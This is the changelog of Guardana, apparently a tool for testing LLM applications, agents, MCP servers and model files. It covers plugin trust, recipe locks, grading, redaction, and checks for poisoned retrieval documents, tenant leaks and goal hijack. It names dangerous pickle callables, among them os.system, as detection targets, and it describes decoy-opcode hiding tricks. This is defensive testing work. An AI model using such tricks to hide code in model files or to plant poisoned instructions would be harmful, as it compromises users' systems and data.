- **A model or notebook a rule cannot read causes exit `2` under every preset, including `ci`.** The run records an `unexamined_component` shortfall named by the file beside the rule's inconclusive finding. This covers unreadable or unparseable files, parser and pickle import errors, archive opcode bounds, `.bin` read limits, and unread pickle remainders. A malformed safetensors header now gets the same treatment instead of an `INFO` finding.
- **A rule that attempts cases but grades none exits `2`.** Every declined or undecidable case contributes to `ungraded_cases` under every policy, even with `fail_on_inconclusive` off. Rejected requests with an undeclared `4xx` count too, so `fail_on_error: false` cannot pass a rule that graded nothing.
- **An undeclared HTTP `4xx` during `probe` is a rule request error.** Except for `401`, `403`, `404`, `407`, `408`, `425` and `429`, it appears in `errors[]` with `stage: request` and a body excerpt governed by the run's privacy policy. The run continues, is saved, and exits `2`, or `1` if a finding fails it; it previously exited `4` without saving.
- **A target that fails part-way stops the run with `stopped_by: target_unavailable` and exit `4`.** Connection, DNS, timeout, reset, listed HTTP failures after retries, and unreadable replies count. The reached run is saved, including `run.json`, kept exchanges, reporter submission and a recipe artifact; cut-off rules stay out of `rules_run` and record `stage: target`. Move tests that expected read-timeout exit `2` to `4`. `Verifier` returns the stopped `Verification`; `monitor` treats the cycle as unsampled but alerts on a failure already proved.
- **`guardana.supply_chain.pickle_opcode` reports one `CRITICAL` finding per file.** It names every non-allowlisted callable, includes each callable's archive member in the detail, and uses `unpickling imports N non-allowlisted callable(s) (set <12 hex>): a, b`. Every fingerprint for this rule changes. Regenerate baselines and waivers that cover it.
- **`guardana pack validate` checks who registered each rule, evaluator, target and taxonomy framework.** The declaring distribution must be the registering distribution; built-in frameworks belong to `guardana-core`. An id with no identifiable distribution fails. Packs that claim another distribution's evaluator, target or framework need corrected declarations.
- **`guardana-collector` exits `4` when a command cannot open the database connection.** This includes `status`; errors after the connection opens still exit `1`. Move checks for connection failure from exit `1` to `4`. The CLI, readiness, authentication and migrate-on-start messages withhold database URL passwords.
- **MCP authorization discovery dials only a checked address.** It resolves each host once, blocks non-global addresses beside a nonlocal server and all cloud metadata addresses, pins server-chosen redirect hops, and uses no `HTTP(S)_PROXY`. It preserves the host for `Host` and TLS, and the operator's path on redirects to the operator's origin. Server locality comes from its connected address; `guardana.mcp.unauthenticated_access` uses the same rule for severity. Third-party MCP `Sender` implementations must accept `discovery`.
- **Persisted formats have changed; 0.37 refuses them.** Runs use schema `16` ([`run-v16.schema.json`](schemas/run-v16.schema.json)) for `stopped_by: target_unavailable`, `empty_target`, `ungraded_cases`, `target_declined`, `run.recipe.source: target` and `run.execution.max_requests_per_minute`; schema-15 rates migrate as `null`. Plans use schema `4` (`plan-v4`) with `budgets.max_requests_per_minute` and `minimum_wall_time_seconds`. Recordings write format `3` (`recording-v3`) and read formats 1–3. Recipes accept schema `3` (`recipe-v3`); `recipe lock` writes schema `2` (`recipe-lock-v2`) and reads schema 1. Upgrade every reader together.
- **Dataset case tags cannot start with `declined:`.** The prefix is reserved, like `sample:`, in the loader and both dataset schemas. Rename any case tags that use it.
- **A scan records symlinked directories and broken symlinks as unread sources.** It does not walk a symlinked directory, and the run exits `2` under the default `fail_on_error`; both cases were silently skipped before. Scan the link's target directly, or exclude the link.

### Added

- **An adapter file describes a guarded application's declines.** `declines:` uses `name`, `status`, optional `path` and `equals`, and `as: refusal | ungraded`. A status alone allows only `ungraded`; `2xx` needs a `path`, and text at `response_path` is graded. A decline is not retried and counts once. `ungraded` gives `target_declined`; `refusal` goes to `Evaluator.read_decline`: `keyword`, `canary`, `llm_judge` and `guard` pass without a judge call, `answered` and `reference_judge` fail, and others stay inconclusive. Earlier failures stand; `declined:<name>` trials skip judge-error correction.
- **`retry_statuses:` lets an adapter replace its retry statuses.** The default is `[429, 503]`; `[]` disables status retries. Entries may be `408`, `425`, `429` or `500`–`599`.
- **`metadata_paths:` copies selected reply fields into `Exchange.meta`.** An adapter may name at most 16 fields; nonscalar values and values over 1,024 characters are omitted. A judge's adapter refuses `declines:` and `metadata_paths:`.
- **`budgets.max_requests_per_minute` paces every request, including retries.** `--max-requests-per-minute` sets it on `probe`, `grade` and `plan probe`; the target and each judge have separate meters. `plan probe` shows the wall time its estimated requests need and exits `3` when `max_duration` is below that time.
- **`policy.fail_on.min_graded_share` can require a minimum share of graded cases.** A rule below the configured share records `ungraded_cases`. The value must be in `(0, 1]`; it is unset by default and in every preset.
- **Recipe schema `3` can name an installed target.** `subject.target: {locator, options}` selects it as `probe --target` does. The lock pins its scheme, distribution and version, and reports drift as `target_changed`.
- **Recipe lock schema `2` pins directory and URL installs by their files in `sources:`.** Editable installs use source files, excluding the recipe lock and artifact, VCS and tool caches, and editor files; other installs use `RECORD`, with external scripts and data pinned by content and generated entry-point scripts excluded. Unsupported `.pth` hooks, code outside the editable folder and legacy installs without a direct URL stay `unpinned` with a reason. Loaded movable distributions and installed requirements are pinned or listed under `unpinned` with a reason. Drift is `source_added`, `source_removed` or `source_changed`.
- **Recordings preserve declined requests and reply metadata for `guardana grade`.** Regrading sees the same decline as `probe`. `case add` refuses a declined line, `case list --show` labels it declined, and `target inspect` reports a capability as unknown when its prompt was declined.

### Changed

- **Terminal, SARIF and JUnit outputs call each shortfall `coverage missing (<kind>)`.** Under `metadata_only`, the CLI still shows a target failure's status and body size while the saved run withholds its reason.
- **Target-declared secrets are withheld as `[redacted:credential]` in every evidence mode.** This covers API keys, an adapter's `${VAR}` values and credential headers, tokens after a scheme word, pack target values from `SendsSecrets.sent_secrets()`, and MCP bearer tokens. Redaction applies to failure messages, evidence, rationales, kept exchanges and `monitor` alerts; failure messages are cut at 500 characters. `Verifier` refuses a target with a failed declaration before sending.
- **Principle 3 says traffic goes only to destinations the run names.** These are the target under test, a judge or guard configured by the profile, and authorization metadata advertised by the target itself.
- **`guardana.supply_chain.chat_template` grades every `tokenizer.chat_template.*` key in a GGUF file.** Named templates such as `tool_use` now count alongside `tokenizer.chat_template`.

## [0.37.0] - 2026-10-03 — regression cases, synthetic fixtures, stateful doubles, and retrieval checks

### Added

- **`guardana case add` turns a kept failure into a proven regression pair; `guardana case list RECORDING` locates the exchange.** `case add RULE --from RECORDING (--key KEY | --line N) --expect JSON --accepted-file FILE --version V` checks both replies; use `--input-file` for altered input, `--observed-file` for redaction, and `--write` to commit. Reply text appears only on a terminal or with `--show`; exit `1` means a side graded the wrong way, `2` a side declined, and `3` a refused input or an evaluator that cannot prove.
- **`guardana-fixtures.yaml` declares synthetic tenant data, and `guardana fixtures render` prepares documents for seeding.** `guardana fixtures render FILE --out DIR` writes `DIR/documents.jsonl`; `data: synthetic` is a declaration, not a verified property. Invalid tenancy, credentials, tools, or markers exit `3`; see [`fixtures-v1`](schemas/fixtures-v1.schema.json) and [`docs/usage-fixtures.md`](docs/usage-fixtures.md).
- **`--fixtures` checks tenant boundaries and poisoned documents through the application's own index.** `probe --fixtures FILE`, `plan probe --fixtures FILE`, and `subject.fixtures` select `guardana.tenancy.cross_tenant_answer` and `guardana.retrieval.poisoned_document`. Leaked markers fail; unreachable controls cause `seed_not_reached` and `indeterminate` (exit `2`), while an omitted seeded check causes `demanded_check`.
- **`guardana.core.doubles` supplies tenant-scoped, stateful tools inside the application.** `open_doubles(FILE, trace=PATH)` and `with doubles.acting_as(tenant):` isolate reads and changes; `send` records an effect. Native traces record tool activity, not a tenant verdict; an empty trace is refused by `analyze-trace` (exit `3`). See [`docs/usage-doubles.md`](docs/usage-doubles.md).
- **A reference application exercises the seeded checks against a tenant-filtered index and stateful tools.** The installed CLI with `--fixtures` exits `0` when controls pass, `1` for a tenant leak or followed poisoned instruction, and `2` when seeded data is unreachable.
- **Rules can report coverage shortfalls, price requests for a target, and say when they have nothing to check.** `RuleContext.shortfall(CoverageShortfall)`, `Rule.estimated_requests_for(target)`, and `Rule.not_applicable_to(target)` feed runs and `plan`. `guardana rule test` treats a sample with a shortfall and no finding as `inconclusive`; `Capability.SEEDED_DATA` exposes `SeededData` through `SeededTarget` without changing extension API `2`.
- **`create_trace` starts an exclusive trace whose header is written with its first span.** An unused trace stays empty. `SinkMap` accepts `read_only` tools; see [`docs/writing-an-integrator.md`](docs/writing-an-integrator.md).

### Changed

- **Regression pairs are regraded in `guardana rule test`, `recipe lock`, `recipe lock --check`, `recipe run`, `probe`, `grade`, `monitor`, `plan`, and `Verifier`.** A broken pair makes the lock commands exit `1` without writing and `recipe run` exit `3` without sending. Other runs record a `regression` error and cannot pass with `fail_on_error`.
- **An evaluator cannot pass an empty or whitespace-only reply.** A `pass` becomes `inconclusive` for built-in rule kinds, calibration, and `guardana.core.evaluator.grade`; a `fail` remains a finding. Trajectories are exempt.
- **`keyword` and `answered` accept `expect.refusal_markers` for refusals in other languages.** Matches ignore case, apostrophe style, and Unicode form; invalid or too-short markers are refused at load. Add relevant phrases so those refusals do not grade as compliance; see [`docs/writing-rules.md`](docs/writing-rules.md#refusals-in-another-language).
- **`guardana-cli`, `guardana-rules`, and `guardana-report` require matching distribution versions.** `scripts/bump_version.py` writes exact pins, and `guardana --version` prints the product version followed by `guardana-cli`, `guardana-core`, `guardana-rules`, and `guardana-report` versions.
- **Non-auth client and server errors include the start of the endpoint response.** Credential values appear as `[redacted:credential]`; under `metadata_only`, only body size appears. Auth failures keep their existing advice, and exit codes stay the same.
- **Format `2` datasets can hold paired `observed` and `accepted` replies ([`dataset-v2.schema.json`](schemas/dataset-v2.schema.json)).** Suites with pairs must remove `sample:` and set `gate.min_pass_rate` to `1`; format `1` remains readable ([`dataset-v1.schema.json`](schemas/dataset-v1.schema.json)). Live runs neither send nor grade the stored replies.
- **Schema `2` recipes lock `subject.fixtures` and every tenant adapter ([`recipe-v2`](schemas/recipe-v2.schema.json)).** Before `recipe run` sends, tenant secrets must be distinct and adapters must match their pins; missing keys or changed adapters exit `3`, and `subject.fixtures` cannot coexist with `subject.recording`. Schema `1` remains readable; readers limited to schema `1` refuse schema `2`.
- **Saved runs use schema `15` to record `run.fixtures` and `run.evaluators[].deterministic`.** `run inspect` shows fixtures and prints `deterministic — no error rate` where applicable; `Verifier` accepts `fixtures`. Schema `14` runs migrate with no fixtures and evaluators marked nondeterministic.
- **`guardana diff` is incomplete (exit `2`) when fixture declarations or marker algorithms differ between runs.** An item checked on only one side no longer appears to be a fixed leak.
- **`recipe run` records `subject_kind` in format `2` recordings ([`recording-v2.schema.json`](schemas/recording-v2.schema.json)); `probe --keep-exchanges` leaves it unset.** With `subject.recording`, `subject.kind` may be omitted when the recording supplies it; mismatched or missing kinds exit `3` before grading. Format `1` remains readable, and `subject.kind` stays required with `connection`.
- **Native traces reject unknown keys, wrong types, `null`, and values outside [`trace-v3.schema.json`](schemas/trace-v3.schema.json) (exit `3`).** Producers must use only schema keys and values, supply required `sink` and `outcome`, and write text parts as `{"type": "text", "content": …}`; older files may now be refused. `guardana trace inspect` counts `messages_without_text`; `otel` remains tolerant.
- **Runs pin framework catalogues registered by installed packs.** `pack lock` pins controls added to built-in frameworks too, and `guardana diff` compares every catalogue held by a framework.
- **`guardana rule test` treats a finding beside an inconclusive verdict as `finding`.** This matches the run gate.
- **`recipe lock` and `recipe lock --check` refuse configurations that cannot pass (exit `3`, without writing).** As in `plan probe`, this includes a fixture check omitted by the profile or a stopped recording.
- **`probe --fixtures` refuses credentials that authenticate as the run's own connection (exit `3`).** This includes `--api-key-env` and `--adapter` when their variable, adapter, or sent secret matches a tenant connection.
- **`config validate`, `config explain`, and `doctor --profile` load the files named by a profile.** Invalid `contracts:`, `calibrations:`, or `rules.paths` entries are reported together and exit `3`; `config explain` also lists loaded files. `doctor` warns when a `plugins.allow` entry supplies no installed Guardana entry point.
- **`guardana.supply_chain.pickle_opcode` scans every ZIP entry and bounds archive work.** It skips raw tensor storage beside `data.pkl`, while duplicate names are scanned separately; limits are reported as not scanned. A storage-shaped entry without `data.pkl` remains in scope.
- **`guardana.supply_chain.hallucinated_package` follows the scan's file scope.** Excluded paths and `site-packages` no longer count as local modules or declarations that hide an undeclared import.

### Fixed

- **Secrets stay out of connection and error messages.** Judge failures follow the run's privacy policy; under `metadata_only`, unusable replies and unreachable endpoints show size only. Resolved connections and adapters no longer expose API keys or expanded headers.
- **`plan probe --target` prices the canary rules that `probe` runs.** A target with a planted system prompt now contributes those requests to the plan ceiling.
- **`plan probe` shows retries omitted from its request ceiling.** Its human output states `plus up to N retries`, which can count against `--max-requests`; plan JSON is unchanged.
- **`probe --keep-exchanges` works with a pack's `--target` built on `EndpointTarget`.** Kept and canary-planted views retain the target's `chat` and `offer_tools`; only targets that keep no exchanges are refused (exit `3`).
- **`_codecs.encode` is no longer a dangerous-import finding.** A dangerous global beside it remains in scope.
- **The target conformance kit accepts `EndpointTarget` on `ollama`, `tgi`, and adapter transports.** `CALL_TOOLS` comes from the transport when a subclass inherits `offer_tools`; targets that replace it still declare the capability.
- **`guardana new-pack` registers its taxonomies before its rules load.** `provide_rules()` can cite its own framework, and `guardana.core.taxonomy.register_all` leaves none registered if one reference conflicts.
- **Unreadable safetensors files are reported as not scanned.** They no longer produce structural findings about bytes that were not read.
- **Collector error bodies are bounded at 64 KiB.** An endless response cannot exhaust memory while an error is read.
- **The rule-authoring, profile, and install guides match the available behavior.** They name `requirements*.txt`, `pyproject.toml`, `grade`, `analyze-trace`, and `--profile`; `deploy/docker/README.md` shows image digest pinning.
- **Command examples and exit guidance match the CLI.** Saved probes use `--format json`; a scan's exit `1` reaches comparison; `guardana diff` exit `0` means nothing worse at the configured bars; and collector installation includes `serve`. Recording gaps, `pack validate`, plugin trust, and unreadable Python files are clarified.

## [0.36.0] - 2026-10-02 — recipe locks, shared endpoint connections, token counts, and coverage shortfalls

### Added

- **`guardana.core.testing.fake_github_pat` provides a fine-grained GitHub token shape for redaction tests.** `fake_secrets()` includes it alongside the AWS, OpenAI and JWT shapes.
- **[`docs/providers.md`](docs/providers.md) documents what each provider and adapter carries and retries.** It covers the system message, tools, token counts and tool turns. A conformance suite checks openai, ollama, tgi, the adapter and LangChain against the table using a local double.
- **Endpoint commands and judges can share connection settings.** `--adapter` works on `plan probe`, `target inspect` and `monitor`; a judge block accepts `provider` and `adapter`. The same URL, model, provider, key variable and adapter file can be used to plan, inspect, probe and monitor a guarded endpoint and use it as a judge. A judge's identity includes its provider and adapter only when set, so existing identities stay the same.
- **`guardana recipe lock` pins a team's checks, and `guardana recipe run` runs them from that lock.** Write `guardana-recipe.yaml` to name the profile and an `application` or `model_harness` that answers through a connection or recording. `recipe lock` writes `guardana-recipe.lock.yaml` without sending a request or reading a key. It records the recipe, Guardana version, plugin trust, profile digest, every selected rule's digest and distribution, every evaluator's origin, judge identity and calibration, configuration skips, and adapter and system-prompt files; a suite's digest covers its dataset. `recipe lock --check` exits `1` when a pin moves. `recipe run` sends nothing if a pin moved (exit `3`); otherwise it writes `run.json`, `report.txt`, `junit.xml`, the recipe and the lock to a directory it replaces whole, so an interrupted or refused run cannot leave an earlier green result behind. Every locked rule must finish. A skipped rule, including one with no answer in a recording, is a `demanded_check` coverage shortfall that no `fail_on_*` switch can pass. Checks from a distribution installed from a directory or URL are reported as unpinned (exit `2`) and named in the run report. The subject kind appears in the terminal report, JUnit suite name, `run inspect` and `diff`. See [`docs/usage-recipe.md`](docs/usage-recipe.md) and the [`recipe-v1`](schemas/recipe-v1.schema.json), [`recipe-lock-v1`](schemas/recipe-lock-v1.schema.json) and [`artifact-v1`](schemas/artifact-v1.schema.json) formats.

### Changed

- **Saved runs use schema 14.** `run.recipe` records the recipe name and digests, subject kind and source, and unpinned checks. `run.configuration.provider` records the provider wire. `adapter_digest` and `system_prompt_digest` now record the adapter file as written and the operator's system-prompt file, never a planted canary. Coverage shortfalls can be `incomplete_recording` or `demanded_check`. A schema-13 run migrates with `recipe` and `provider` null.
- **The adapter retries `429` and `503` within `--max-requests`, honoring `Retry-After`.** It does not retry `500`, `502` or `504`, which an application may return after acting.
- **Token ceilings now work with Ollama token counts.** LangChain tool turns also carry token counts, so an agent run under a token ceiling can continue past its first tool turn.
- **`usage.requests_missing_token_counts` includes requests that report only one token count.** For example, an Ollama reply to a cached prompt counts as missing a count, while its reported count still contributes to the sum.
- **Breaking: a run refuses a connection it cannot honor before sending a request (exit `3`).** This includes `--api-key-env` or judge `api_key_env` naming an unset or empty variable, which previously sent no key; `--adapter` combined with `--api-key-env` or an explicit `--provider`, which the adapter ignored; adapter `url:` differing from `--url`, which previously replaced it while the run named `--url`; adapter `method:` other than `POST`, which was ignored; and a misspelled key or block under `evaluators:`, which was ignored despite the error described in `profiles.md`. `plan probe` and `plan grade` read no key.
- **`calibrate` follows the profile's `budgets:`.** If a budget stops calibration, it exits `6` and records nothing.
- **`probe --mcp` rejects endpoint settings it previously ignored (exit `3`).** Do not pass `--url`, `--model`, `--provider`, `--api-key-env`, `--adapter` or `--system-prompt-file` with it.
- **`guardana diff` identifies recorded configuration changes.** When both runs recorded them, it names changes to the profile, provider wire, adapter file or system prompt so they are not mistaken for changes in the system.

### Fixed

- **The terminal report escapes bidirectional controls and Unicode line separators in target text.** U+202E and other explicit direction controls (U+061C, U+200E, U+200F, U+202A to U+202E, U+2066 to U+2069), plus U+2028 and U+2029, previously reached the terminal and could change how a finding appeared to read. They now print escaped, as `\u202e`.
- **garak `eval` imports use garak's output counts.** `total_evaluated`, or `total` before garak 0.14, counts passed and failed outputs; `nones` counts undecided outputs separately, and `total_processed` includes them. Previously, the reader assumed totals included undecided outputs and read only `total_evaluated`, leaving every record from before garak 0.14 unreadable; a record stating more passed outputs than it evaluated produced a negative failure count and was imported as a failed claim. Records with counts that do not match their totals, no scored output or no undecided count now go to the errors channel and are not counted as clean.
- **A graded recording from a budget-stopped probe cannot pass.** Previously, a suite could clear its bar despite unrecorded trials being counted as failed; the stop appeared only in `run.recording.origin`. The graded run now has an `incomplete_recording` coverage shortfall naming the origin run. It is indeterminate (exit `2`) unless a finding fails it (exit `1`), and `plan grade` refuses it.
- **An unknown `--provider` or unreadable `--system-prompt-file` is invalid usage (exit `3`).** On `probe`, `plan probe`, `target inspect` and `monitor`, these previously ended as an internal error (exit `5`).
- **`plan probe` rejects a token ceiling that `probe` rejects.** A plan no longer prices a run that cannot start.
- **The adapter sends its body as `application/json` unless its `headers:` specify another type.** Previously it sent no content type, so urllib labeled the JSON form-encoded.

## [0.35.0] - 2026-10-02 — grading prior answers, kept probe exchanges, paired diffs, and secret redaction

### Added

- **`guardana grade` grades answers your application already gave without sending it a request.** It reads a recording: a JSONL file of questions and replies you wrote, or exchanges a probe kept. It runs suites, single-turn rules and scenario rules with the same evaluators, gates and saved-run document as `probe`. The recording names what answered (`name`, `version`) and states whether its replies are verbatim. Missing evidence never passes: a rule with no recorded answer is skipped as `not_recorded`; an unrecorded question, an altered reply, an unsolicited reply, and a rule a kept probe planned but never answered produce errors or ungraded trials. A recording kept at other trials per case is refused (exit `3`). Canary, tool and MCP rules are skipped when the recording lacks a required capability. A judge under `evaluators:` is called as in a probe; `grade` states where its calls go and how many there can be before the first call. See [`docs/usage-grade.md`](docs/usage-grade.md); the format is [`recording-v1.schema.json`](schemas/recording-v1.schema.json).
- **`guardana probe --keep-exchanges` keeps every chat exchange beside the saved run.** Beside `run.json`, it writes `run.exchanges.jsonl` with the plain pass's exchanges as each rule sent them. It redacts span by span under every evidence mode and marks each changed reply as altered so a regrade never grades it. `privacy.keep_exchanges: true` does the same from a profile. Keeping exchanges requires `--format json --output` and is refused with `--mcp`, `--target` or `evidence_mode: metadata_only` (exit `3`). The system prompt, canary passes and tool offers are never kept, and the collector never receives the file.
- **`guardana plan grade` prices a grade without making it.** It reports the judge calls a grade requires and makes no target request.
- **Python exposes `Verifier.grade(path)`, `Verification.exchanges`, `exchanges_path()` and `RecordingRefusedError`.** `save()` writes kept exchanges beside the run. `Evaluator.assessor_id` names the id an evaluator's verdicts carry before any verdict exists; a third-party evaluator whose verdict ids differ from its `id` should override it.

### Changed

- **Saved runs use schema 13 and keep the graded execution apart from its grading.** A probe that kept exchanges records `run.exchanges`, including the sidecar's digest, count and altered replies. A graded run records `run.recording` and the recording's digest in `run.target.document`, with `run.target.ref` set to `recording:<subject>`. `run.evaluators[].judge` records each judge's identity; `assessments[].reason` records why a trial was not measured (`not_recorded`, `reply_altered`, `declined`). `not_recorded` is a new skip reason. A schema-12 run migrates with all of these fields `null`.
- **`guardana diff` leaves out a rule graded by another evaluator or judge.** Its findings are neither new nor resolved, its measurements are not paired, and the comparison is incomplete (exit `2`), as for a changed trial count. When one run grades exchanges the other kept, a note says both graded the same recorded replies.
- **Profiles can set `privacy.keep_exchanges`.** Profiles have no schema version and refuse unknown keys, so a profile using it fails to load on 0.34 and earlier.
- **The documentation drops superseded audits and describes current behavior.** Eight design documents whose decisions now live in newer designs or in `ROADMAP.md` leave the site: the 0.21, 0.22, 0.23, 0.25 and 0.26 audits, the framework usability audit, the collector domain model and the production intake design. Links to them point at their last published version on GitHub. Seven implemented designs are labelled implemented rather than accepted. Pages that said an unreachable judge yields an unverified check now say it stops the run with exit `4`. `scan`, `analyze-trace` and the feature list name `--reporter` as the one network connection they open; `how-it-works.md` counts `analyze-trace` among the run modes; and `monitor`'s example alert matches what a failing gate prints.

### Fixed

- **`guardana diff` pairs cases in saved quality-suite runs.** Previously, a saved run gave `diff` no trials-per-case count for a suite, so every suite case read as unmeasured: nothing was paired, an ungraded case was not named, a suite whose cases flipped from pass to fail showed no regression, and a changed trial count went unnoticed. The count now comes from the suite's summary.
- **Evidence redaction removes every secret shape the output-secrets rule detects.** Previously, a fine-grained GitHub token (`github_pat_…`), the body of a PEM or PGP private-key block, a token followed by an underscore suffix, and any key written straight after a non-ASCII letter (`密钥ghp_…`) could remain in saved runs, SARIF, JUnit and the collector while `guardana.output.secrets` reported them. A test now holds the redactor to every pattern that rule uses. A baseline written over such evidence no longer matches its finding; recreate it.
- **An unreachable judge during `probe --mcp` now exits `4`.** Previously, a pack rule that grades an MCP server with a judge configured under `evaluators:` ended the command with exit `5` when the judge could not be reached or refused the request. The error now names the judge's block (`evaluators.llm_judge`), as it does for `--url`, and no run is written.
- **The distributions' build provenance names only wheels and sdists.** Previously, the release workflow attested every file in `dist/`, including the `.gitignore` that `uv build` writes there, so `gh attestation verify` listed eleven subjects for ten distributions.
- **CI and the release run on a named Ubuntu 24.04 image instead of `ubuntu-latest`.** GitHub moves `ubuntu-latest` to Ubuntu 26.04 from 19 October 2026, and that image's archive has no PostgreSQL 16 client for the collector's backup test. A test now refuses a moving runner label.

## [0.34.0] - 2026-10-01 — breaking plugin trust, Python verification, and checks that refuse missing evidence

### Changed — breaking

- **Python callers must state plugin trust.** `Registry.discover(trust)` requires a `PluginTrust`, `PluginTrust` requires a `mode`, and `discover_packs`, `installed_packs`, `installed_manifests` and `unmanifested_packages` also require trust. Previously, omitting trust imported every installed entry point (`all`), the one remaining path that loaded an unadmitted pack. Write `PluginTrust(mode=PluginMode.BUILTINS)` for Guardana's checks, `PluginTrust(mode=PluginMode.ALLOWLIST, allowed=frozenset({"<distribution>"}))` to admit a pack, or `PluginTrust(mode=PluginMode.ALL)` for the old behavior. Omitting trust now raises `TypeError`. The tests written by `guardana new-pack`, and the example pack's tests, admit their own distribution by name. Commands are unaffected because each already states its trust.
- **`guardana.testing.assert_secure` loads only Guardana's own distributions unless told otherwise.** It accepts `trust=`; when omitted, the profile's `plugins:` decides, and without one only the built-ins load, as on the command line. Pack tests that relied on `assert_secure` loading the pack now pass `trust=`. Through the new Python API, it runs checks as `guardana probe` does: endpoints get canary passes, profile calibrations apply, and judges under `evaluators:` are built and called with their key read from the environment. Previously, a judge-graded rule could not run and was recorded as an error, which failed the assertion. A trace target's rules still run directly, as before. A target object runs once; a module-scoped fixture passed to two tests raises `TargetReusedError` on the second, so build a target per test. An unreachable target raises `TargetUnavailableError` instead of the transport's `URLError`.

### Added

- **The supported Python API, `guardana.core.verify`, runs verification and returns typed results.** `Verifier(trust=...)` runs what `guardana scan` and `guardana probe` run: discovery under stated trust, local rules, calibrations, canary passes, redaction, the baseline, the gate and the saved-run manifest. Its frozen `Verification` contains the result, manifest, gate, exit code, open questions and each judge's spending. It returns these for passed, failed, indeterminate and budget-stopped runs; outcomes do not raise. Conditions that stop a run raise a subclass of `VerificationError`. `scan` and `probe` use this API. Tests compare their saved runs for every outcome, including runs with a pack's target, a team's local rule or a pack's private evaluator. [`docs/python-api.md`](docs/python-api.md) describes the supported surface and what remains internal.
- **The README links the OpenSSF Best Practices badge at passing level.** [The project's entry](https://www.bestpractices.dev/projects/15119) publishes the answer and evidence for every criterion.

### Changed

- **Saved runs use schema 12 and record what the scan covered.** A run records `scope`: every file listed in a file run, each exclude and its source (`profile` or `ignore_file`), and the directory names every scan skips. It also records `run.configuration.plugins` for the trust in force and the `unexamined_component` shortfall kind. `run.configuration.profile_digest` is now written over every resolved-profile setting except its name, source and `plugins:`, so a narrowed profile with a preset's name no longer reads as that preset. A schema-11 run migrates with null `scope` and `plugins`, meaning unknown. `Registry.trust` reports the trust used for discovery, and a file target can report excludes through `file_scope()`.

### Fixed

- **`probe --mcp` and `scan` now grade with the calibrations recorded in the saved run.** Previously, both recorded the profile's calibration files while running rules without them, making a judge-graded check appear calibrated when it was not. Each run now reads the files once and passes the same records to the rules and the manifest.
- **Under `privacy.evidence_mode: metadata_only`, a waiver again covers only its finding.** Previously, every withheld summary had the same note. Because waivers match rule, file and summary, a baseline for one secret could waive a second secret later added to the same file, and the scan exited `0`. The note now includes a 12-character digest of the summary as `redacted` would show it. Baselines written under `metadata_only` before this release no longer match their findings. Recreate them with `guardana baseline create` or `scan --write-baseline` and carry the reasons over.
- **Supply-chain readers now leave unread content unverified and inspect the pickle calls they reach.** `guardana.supply_chain.pickle_opcode` applies every opcode's stack effect and reads `INST`. A decoy dropped by `POP`, `POP_MARK`, a tuple, `DUP` or a skipped memo slot can no longer hide `os.system`; a crafted pickle previously exited `0`. Its allowlist names exact tensor, array and container rebuilders instead of the top-level packages `torch`, `numpy` and `collections`. Calls such as `numpy.testing._private.utils.runstring` or `torch.hub.load` are now critical where they previously passed. An unreadable model config, XML model, dependency manifest, `setup.py`, model card, notebook, agent rule file, possible MCP tool manifest or text file scanned for secrets is unverified. So is one longer than the 16 MiB read bound; a key after 16 MiB of padding previously passed. An ONNX walk that exhausts its field budget, or a chat template cut by the read bound, is unverified even if it found a lead.
- **Traces and model formats now report content they cannot read or validate.** A garak `eval` record with no failure count or a noninteger count is unreadable, rather than passed. Every value of a repeated operator domain on an ONNX node or opset import is checked, so a standard domain listed first cannot hide a custom one. Both values of a repeated `metadata_props` key are kept, so a benign entry cannot hide an injected one. A safetensors header is malformed if its `data_offsets` point outside the payload or a tensor entry is not an object. An OpenTelemetry record with native span fields such as `messages` is unreadable instead of silently losing its content. Trace lines are read in pieces bounded by the record ceiling, so a multi-gigabyte line need not fit in memory before the 1 MiB and 64 MiB ceilings apply.
- **Redaction now covers every string carried by a result.** Titles, locations, verdict and assessment rationales, observations, shortfalls and suites are redacted alongside evidence. Previously, a judge reply or imported claim could expose a credential in JSON, SARIF, JUnit, the terminal or the collector. Narrative text retains the size bound and `metadata_only` withholding; names and locations lose only matched spans. One walker covers dataclass fields, including fields added later. Rule ids, framework references and evaluator ids remain unchanged so a broad custom pattern cannot alter mappings or comparison identities. A reply with thousands of matches is redacted in near-linear rather than quadratic time. An unpaired surrogate becomes U+FFFD instead of crashing every renderer. Errors about a `--target` locator no longer print userinfo or query, regardless of scheme.
- **`probe`, the adapter and the collector reporter no longer follow HTTP redirects.** Previously, a POST receiving a 302 to another host was followed as a GET with the `Authorization` header; the prompt never arrived, and the other host's reply was graded. An endpoint or adapter 3xx now exits `4`; a collector 3xx rejects the submission. Under a token ceiling, the first reply lacking the required token count stops the run (exit `6`) instead of allowing unbounded use. Rate-limit retries count toward `--max-requests` and `usage.requests`. The collector envelope's `source` is redacted like findings.
- **MCP checks now leave server errors inconclusive rather than treating them as refusals.** Only `401` and `403` count as a refusal of an anonymous or forged-token request. A `500`, `429`, `503` or JSON-RPC error inside a success status leaves `token_audience` and `unauthenticated_access` inconclusive instead of clean. Queries are redacted from server-advertised addresses (`resource_metadata`, issuers, resources) in evidence. An stdio MCP reply has a 4 MiB cap and a 30 s deadline, so an endless or missing line produces an error instead of a hang or unbounded memory use. A subdirectory the scan cannot list is an unread source that fails the gate instead of disappearing from a clean scan. One the scan can list but cannot enter no longer ends the scan with exit `5`.
- **Agent, trace and contract checks now decline when evidence is missing.** An agent rule's `delivered_by` applies regardless of which evaluator grades it. A judge pass without proof that the payload arrived is inconclusive, and the optional `agent_goal_hijack` rule now declares this requirement. `consent_scope_exceeded` reports a scope used by a client without a consent record and declines when a hop records no scopes. `handoff_authority_expansion` declines when a receiver delegation has unrecorded scopes. The contract `tenant_boundary` declines when a retrieval query names no tenant. The LLM judge reads only the leading verdict word; a reply naming both PASS and FAIL is unparseable, and with `min_agreement` every sample must be readable for a pass.
- **Reports and pack checks now reject misleading output and declarations.** The terminal report and `guardana diff` escape control characters and line breaks in targets that could clear or forge report lines. JUnit replaces XML-forbidden characters, so one NUL no longer invalidates the report. `--format json` writes `gate` and `stopped_by` even without a run manifest. `pack lock` and `pack lock --check` refuse a pack that declares an unregistered id (exit `2`); `--check` reports `distribution_changed` when a pack's name and version come from another distribution. `pack validate` checks each declared id under its own kind and, for installed packs, its own distribution. `check_pack` and `check_packs` take a `Registered`; the earlier flat set of ids still works with a `DeprecationWarning`.
